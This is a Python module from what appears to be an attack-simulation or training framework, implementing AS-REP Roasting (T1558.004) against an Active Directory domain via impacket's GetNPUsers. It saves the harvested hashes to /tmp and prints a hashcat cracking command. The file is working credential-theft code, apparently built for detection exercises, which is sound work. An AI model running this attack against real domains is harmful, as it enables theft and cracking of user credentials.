#!/usr/bin/env python3
# attack-sim/atomic-attacks/asreproast.py
"""
AS-REP Roasting attack - T1558.004

Queries domain for users without Kerberos pre-authentication and extracts
their TGT for offline cracking.
"""

import sys
from pathlib import Path

# Add parent to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1558.004"
TECHNIQUE_NAME = "AS-REP Roasting"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute AS-REP Roasting attack.

    Returns True if successful.
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    # Get credentials
    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Build impacket command
    target = f"{domain.name}/{username}:{password}"
    args = [
        target,
        "-dc-ip", domain.dc_ip,
        "-request",
        "-format", "hashcat",
        "-outputfile", "/tmp/asrep_hashes.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="GetNPUsers",
        args=args,
    )

    if result.success:
        output_callback("\n[+] AS-REP Roasting complete!")
        output_callback("    Hashes saved to: /tmp/asrep_hashes.txt")
        output_callback("    Crack with: hashcat -m 18200 asrep_hashes.txt wordlist.txt")

    return result.success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true", help="Don't execute, just show commands")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)

    success = run(config, difficulty, logger, args.dry_run)

    log_path, answer_path = logger.finish_scenario()
    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
